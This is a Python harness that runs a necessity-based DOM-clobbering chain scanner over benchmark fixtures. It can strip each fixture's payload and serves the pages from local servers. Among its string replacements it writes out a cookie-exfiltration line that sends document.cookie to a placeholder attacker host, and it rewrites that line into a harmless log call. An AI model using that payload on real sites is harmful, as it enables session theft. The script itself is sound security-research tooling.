#!/usr/bin/env python3
"""Run the necessity-based chain scanner over the multi-gadget fixtures.

Two modes answer two different questions:

  seeded   the fixture keeps its documented payload, as in the original
           benchmark. This measures whether necessity analysis can *explain*
           a chain the fixture already demonstrates.

  stripped the fixture's own clobbering payload is removed, so the scanner
           must synthesize the markup from anchors alone. This measures
           whether the scanner finds a chain *without* being handed one.

The payload block is the region between the fixture's CLOBBERING PAYLOAD
banner and the first executable <script>. Removing it leaves the vulnerable
application code untouched.
"""

import argparse
import json
import os
import re
import socket
import subprocess
import tempfile
import threading
import time
from functools import partial
from http.server import SimpleHTTPRequestHandler, ThreadingHTTPServer
from pathlib import Path

REPO = Path(__file__).resolve().parents[2]
SCAN = REPO / "tasks" / "dom-clobbering-site-scan" / "scan-necessary.sh"


def free_port():
    with socket.socket() as sock:
        sock.bind(("127.0.0.1", 0))
        return sock.getsockname()[1]


class QuietHandler(SimpleHTTPRequestHandler):
    def log_message(self, fmt, *args):
        pass


class NoopScriptHandler(SimpleHTTPRequestHandler):
    """Answers placeholder attacker hosts with a harmless script."""

    def do_GET(self):
        body = b"console.log('LOCAL_NOOP_SCRIPT_LOADED');\n"
        self.send_response(200)
        self.send_header("Content-Type", "application/javascript")
        self.send_header("Content-Length", str(len(body)))
        self.end_headers()
        self.wfile.write(body)

    def log_message(self, fmt, *args):
        pass


def strip_payload(html, name):
    """Remove the documented clobbering payload, keeping application code."""
    uncommented = re.sub(r"<!--[\s\S]*?-->", lambda m: " " * len(m.group()), html)
    first_script = re.search(r"<script\b", uncommented, re.IGNORECASE)
    if not first_script:
        raise RuntimeError(f"{name}: no executable script found")
    body = re.search(r"<body\b[^>]*>", html, re.IGNORECASE)
    if not body:
        raise RuntimeError(f"{name}: no body element found")
    start = body.end()
    end = first_script.start()
    if end <= start:
        raise RuntimeError(f"{name}: script precedes body start")
    return html[:start] + "\n" + html[end:]


def prepare(dataset, mode, sink_port, dest):
    for source in sorted(dataset.glob("chain_*.html")):
        html = source.read_text(encoding="utf-8")
        if mode == "stripped":
            html = strip_payload(html, source.name)
        html = html.replace("fetch('https://attack.hulk/x?c='+document.cookie)",
                            "console.log('SAFE_CHAIN_10_REACHED')")
        html = html.replace("alert(document.domain)", "console.log('SAFE_CHAIN_08_REACHED')")
        html = html.replace("alert(1)", "console.log('SAFE_DOMC_HANDLER_REACHED')")
        html = html.replace("https://attack.hulk", f"https://127.0.0.1:{sink_port}")
        html = html.replace("http://attack.hulk", f"http://127.0.0.1:{sink_port}")
        html = html.replace("https://xxx.xxx.xxx", f"https://127.0.0.1:{sink_port}")
        (dest / source.name).write_text(html, encoding="utf-8")
    return dest
def main():
    parser = argparse.ArgumentParser()
    parser.add_argument("--dataset", default=str(REPO.parent / "data" / "multi-gadget-chains"))
    parser.add_argument("--proxy-port", type=int, default=8899)
    parser.add_argument("--mode", choices=("seeded", "stripped"), default="seeded")
    parser.add_argument("--only", nargs="*", default=None, help="fixture stems to run")
    parser.add_argument("--output-dir", default=None)
    parser.add_argument("--max-ablations", type=int, default=12)
    parser.add_argument("--candidate-href", default=None,
                        help="URL the synthesized candidate carriers point at. "
                             "Defaults to a cross-origin URL so fixtures that "
                             "gate on a cross-origin check (chain_02/08/10) can "
                             "reach their sink; pass the site URL to force "
                             "same-origin.")
    args = parser.parse_args()

    dataset = Path(args.dataset).resolve()
    if not SCAN.is_file():
        raise SystemExit(f"Missing scanner driver: {SCAN}")

    site_port, sink_port = free_port(), free_port()
    while sink_port == site_port:
        sink_port = free_port()
    safe_dir = Path(tempfile.mkdtemp(prefix="hulk-necessity-"))
    prepare(dataset, args.mode, sink_port, safe_dir)

    site_server = ThreadingHTTPServer(("127.0.0.1", site_port),
                                      partial(QuietHandler, directory=str(safe_dir)))
    sink_server = ThreadingHTTPServer(("127.0.0.1", sink_port), NoopScriptHandler)
    for server in (site_server, sink_server):
        threading.Thread(target=server.serve_forever, daemon=True).start()
    time.sleep(0.2)

    output_root = Path(args.output_dir) if args.output_dir else Path(tempfile.mkdtemp(prefix="hulk-necessity-out-"))
    output_root.mkdir(parents=True, exist_ok=True)

    # The candidate carriers (anchors, imgs, forms) point at this URL. The
    # fixtures that gate their chain on a cross-origin check
    # (`!scriptUrl.startsWith(window.location.origin)`) only reach their sink
    # when the carrier is cross-origin, so the default is a distinct host. The
    # sink server answers any path, so the carrier resolves regardless.
    candidate_href = args.candidate_href or f"https://candidate.hulk/x/"

    fixtures = sorted(safe_dir.glob("chain_*.html"))
    if args.only:
        fixtures = [f for f in fixtures if f.stem in args.only]

    print(f"Mode: {args.mode} | fixtures: {len(fixtures)} | site port: {site_port}")
    print(f"Candidate href: {candidate_href}")
    print(f"Safe copies: {safe_dir}")
    print(f"Reports:     {output_root}\n")

    results = []
    for page in fixtures:
        url = f"http://127.0.0.1:{site_port}/{page.name}"
        env = os.environ.copy()
        env["HULK_MAX_ABLATIONS"] = str(args.max_ablations)
        proc = subprocess.run([str(SCAN), url, str(args.proxy_port), str(output_root),
                               "--candidate-href", candidate_href],
                              cwd=REPO, env=env, text=True, capture_output=True)
        log_path = output_root / f"{page.stem}.log"
        log_path.write_text(proc.stdout + "\n" + proc.stderr, encoding="utf-8")
        report_path = output_root / f"{page.stem}.necessity-report.json"
        report = json.loads(report_path.read_text()) if report_path.exists() else {}

        baseline = next((r for r in report.get("rounds", []) if r["label"] == "baseline"), {})
        full = next((r for r in report.get("rounds", []) if r["label"] == "full-set"), {})
        row = {
            "fixture": page.name,
            "baseline_flows": len(baseline.get("flows", [])),
            "baseline_observed": baseline.get("observed", []),
            "fullset_flows": len(full.get("flows", [])),
            "verdict": report.get("verdict"),
            "chain": [f"{r['name']}@{r['location']}" for r in report.get("chain", [])],
            "necessary": report.get("necessary", []),
            "not_necessary": report.get("notNecessary", []),
            "sinks": report.get("sinks", []),
            "returncode": proc.returncode,
        }
        results.append(row)
        print(f"{page.name}")
        print(f"   baseline flows={row['baseline_flows']} observed={row['baseline_observed']}")
        print(f"   verdict={row['verdict']} chain={' -> '.join(row['chain']) or '(none)'}")
        print(f"   necessary={row['necessary']} notNecessary={row['not_necessary']}")
        if proc.returncode != 0:
            print(f"   EXIT {proc.returncode}; see {log_path}")
            print(proc.stderr[-800:])
        print()

    summary = {
        "mode": args.mode,
        "dataset": str(dataset),
        "fixtures": results,
        "counts": {
            "total": len(results),
            "chain": sum(1 for r in results if r["verdict"] == "chain"),
            "single_gadget": sum(1 for r in results if r["verdict"] == "single-gadget"),
            "no_chain": sum(1 for r in results if r["verdict"] == "no-chain"),
            "no_flow": sum(1 for r in results if r["verdict"] == "no-flow"),
        },
    }
    (output_root / "necessity-summary.json").write_text(json.dumps(summary, indent=2), encoding="utf-8")

    print("=" * 70)
    print(f"SUMMARY ({args.mode})")
    print(json.dumps(summary["counts"], indent=2))
    print(f"Summary: {output_root / 'necessity-summary.json'}")

    for server in (site_server, sink_server):
        server.shutdown()
        server.server_close()


if __name__ == "__main__":
    main()